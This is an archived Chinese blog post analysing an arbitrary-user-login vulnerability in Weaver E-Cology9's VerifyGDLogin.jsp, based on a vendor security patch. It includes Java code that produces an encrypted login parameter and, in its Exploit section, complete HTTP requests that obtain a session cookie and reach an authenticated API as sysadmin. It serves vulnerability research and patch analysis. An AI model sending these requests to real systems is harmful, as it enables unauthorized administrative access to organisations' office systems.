---
title: 泛微E-Cology9 VerifyGDLogin任意用户登录分析
author: Sp4ce
blog_name: Sp4ce's Blog
blog_url: https://0x20h.com/
source_url: https://0x20h.com/p/134.html
published_at: '2023-11-22'
archived_at: '2026-12-29'
category: 04-vuln-research
tags:
- 日常
- 漏洞分析
summary: 0x01 前言在跟踪泛微补丁包时发现Ecology_security_20230725_v9.0_v10.58.3的SecurityRuleGdLogin0317的补丁疑似修复了一个SQL注入，因此跟踪下看看 上图为补丁关键操作，看内容像是进行了SQL注入检测，后续分析发现是一处任意用户登录
  0x02 分析跟踪关键文件...
license: 版权归原作者所有
content_hash: sha256:3d7e298b999c15d169dc84088798484394056404d5edc4e2ffa1e01a39cbb78c
---

> **原文标题**：泛微E-Cology9 VerifyGDLogin任意用户登录分析
> **作者 / 博客**：Sp4ce（[Sp4ce's Blog](https://0x20h.com/)）
> **原文链接**：<https://0x20h.com/p/134.html>
> **发布日期**：2023-11-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 0x01 前言

在跟踪泛微补丁包时发现`Ecology_security_20230725_v9.0_v10.58.3`的`SecurityRuleGdLogin0317`的补丁疑似修复了一个SQL注入，因此跟踪下看看

![image-20231122152333920](./images/01.webp)

上图为补丁关键操作，看内容像是进行了SQL注入检测，后续分析发现是一处任意用户登录

## 0x02 分析

跟踪关键文件`login/VerifyGDLogin.jsp`

![image-20231122152542202](./images/02.webp)

看源码为从URI中获取`para`、`para1`、`para2`后调用`PoppupRemindInfoUtil.decrypt`对`para2`做解密，然后通过`weaver.login.VerifyGDLogin#getUserCheck`方法进行登录校验

![image-20231122152724573](./images/03.webp)

其中`PoppupRemindInfoUtil.decrypt`方法首先会校验`WEB-INF/prop/AESpassword.properties`中的`pwd`项是否为空，不为空则赋值给`var1`，为空则给`var1`赋值`1`

![image-20231122152924062](./images/04.webp)

然后使用`SM4IntegrationUtil.USE_SM4`方法判断是否启用了国密`SM4加密算法`，如启用则使用SM4解密，否则调用`AES.decrypt`进行解密，默认为`false`

![image-20231122153107029](./images/05.webp)

> 小插曲
>
> - 泛微在`2022-07-26(v10.49版本)`修复了笔者的一个任意用户登录漏洞，`10.49`补丁顺带初始化了`WEB-INF/prop/AESpassword.properties`文件，修复前该文件的`pwd`为字符串`NULL`，修复后为随机字符，因此利用该漏洞**需要配合一处任意文件读取**
>
> ![image-20231122153946663](./images/06.webp)

其中`AES.decrypt`方法如下

![image-20231122153426123](./images/07.webp)

那么加密函数就为`AES.encrypt`，代码如下

```java
public static String encryptAES_SunJCE(String var0, String var1) {
       byte[] var2 = null;
       try {
           KeyGenerator var3 = KeyGenerator.getInstance("AES");
           SecureRandom var4 = SecureRandom.getInstance("SHA1PRNG");
           var4.setSeed(var1.getBytes());
           var3.init(128, var4);
           SecretKey var5 = var3.generateKey();
           byte[] var6 = var5.getEncoded();
           SecretKeySpec var7 = new SecretKeySpec(var6, "AES");
           Cipher var8 = Cipher.getInstance("AES", "SunJCE");
           byte[] var9 = var0.getBytes();
           var8.init(1, var7);
           var2 = var8.doFinal(var9);
       } catch(NoSuchProviderException var10) {
           var10.printStackTrace();
       } catch(NoSuchAlgorithmException var11) {
           var11.printStackTrace();
       } catch(NoSuchPaddingException var12) {
           var12.printStackTrace();
       } catch(InvalidKeyException var13) {
           var13.printStackTrace();
       } catch(IllegalBlockSizeException var14) {
           var14.printStackTrace();
       } catch(BadPaddingException var15) {
           var15.printStackTrace();
       }
       return var2 == null ? "" : Tools.parseByte2HexStr(var2);
   }
```

生成加密数据的代码

```java
package test;
import com.pluginweaver.utils.CryptTool;

public class testAesCrypt {
    public static void main(String[] args) {
        //4DUa6Wq9
        //1
        String cryptStr="1";
        String enStr=CryptTool.encryptAES_SunJCE( cryptStr,"4DUa6Wq9");
        System.out.println(enStr);
    }
}
```

![image-20231122153629277](./images/08.webp)

## 0x03 Exploit

按照前文分析构造好数据包后发送

```
POST /login/VerifyGDLogin.jsp HTTP/1.1
Host: 192.168.232.129
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close
Content-Type: application/x-www-form-urlencoded
Content-Length: 69

para=ViewRequest.jsp&para1=123&para2=E4D160ED60A81E804F24EE2AE592D66F
```

![image-20231122153721657](./images/09.webp)

复制返回的`ecology_JSessionid`访问需要鉴权的接口即可以`sysadmin`登录

```
GET /api/hrm/login/getAccountList?__random__=1700633695101 HTTP/1.1
Host: 192.168.232.129
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded; charset=utf-8
Accept: */*
Referer: http://192.168.232.129/wui/index.html
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: ecology_JSessionid=aaaOhmJeYzN2NbvHFv1Vy;
Connection: close
```

![image-20231122153824074](./images/10.webp)
